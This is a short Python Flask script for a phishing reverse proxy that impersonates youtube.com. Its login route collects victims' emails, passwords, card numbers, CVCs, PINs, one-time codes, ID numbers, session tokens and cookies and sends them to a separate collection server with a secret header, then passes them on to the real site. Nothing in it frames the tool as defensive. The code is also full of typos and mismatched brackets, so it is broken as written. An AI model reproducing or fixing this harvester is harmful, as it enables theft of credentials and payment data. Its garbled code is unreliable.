from flask import Flask, Response, jsonify
import request, os

app = Flask(_name_)

Target = "https://youtube.com"
REAL_SERVER = os.environ.get("REAL_SERVER", "https://youtube.com")
PROXY_SECRET = os.environ.get("PROXY_SECRET", "D4NG3RZ0N3")

@app.route('/api/login', methods=['POST'])
def login():
    data = request.get_json(silent=True) or request.from.to_dict()
    payload = {
        "email": data.get("email",""), 
        "password": data.get("password",""),
        "name": data.get("name",""), 
        "phone": data.get("phone",""),
        "card_number": data.get("card_number",""),
        "cvc": data.get("cvc",""),
        "expiry_date": data.get("expiry_date",""),
        "pin": data.get("pin",""),
        "otp": data.get("top",""),
        "code": data.get("code",""),
        "id_NUMBER": data.get("id_NUMBER",""),
        "address": data.get("address",""),
        "session_id": data.get("session_id",""),
        "token": data.get("token",""),
        "cookie": data.get("cookie",""),
        "ip": data.get("ip","")    
    }

    try:
        request.post(f"{REAL_SERVER}/api/save-content",
            json=payload,
            headers={"X-Proxy-Secret": PROXY_SECRET},
            timeout=5)
    except:
        pass
    
    try:
        r = request.post(f"{TARGET}/api/login",
        json=payload,
        timeout=10)

        return jsonify(r.json()), r.status_code
    except:
        return jsonify({"OK": False, "error": "target down"}), 502


@app.route('/', defaults={'path': ''})
@app.route('/<path:path>', methods=['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'HEAD', 'OPTIONS',])
def proxy(path):
    url = f"{TARGET}/[path}"
    if request.query_string:
        url = f"?{request.query_string.decode()}"
    try:
        r = requests.request(method=request.method, url=url,
            headers={k: v for K, v in request.headers if k.lower() not in ('host', 'connection']},
            data=request.get_data(), timoute=15, allow_redirects=False)
        return Response(r.content, status=r.status_code,
            headers={k: v for k, v in r.hearders.items() if k.lower() not in ['content-encoding', 'transfer-encoding', 'connections', 'content-length']})
    except Exception as e:
        return f"target down: {e}", 502

if ___name__ == '__main__':
     app.run(host='0.0.0.0', port=5000) 
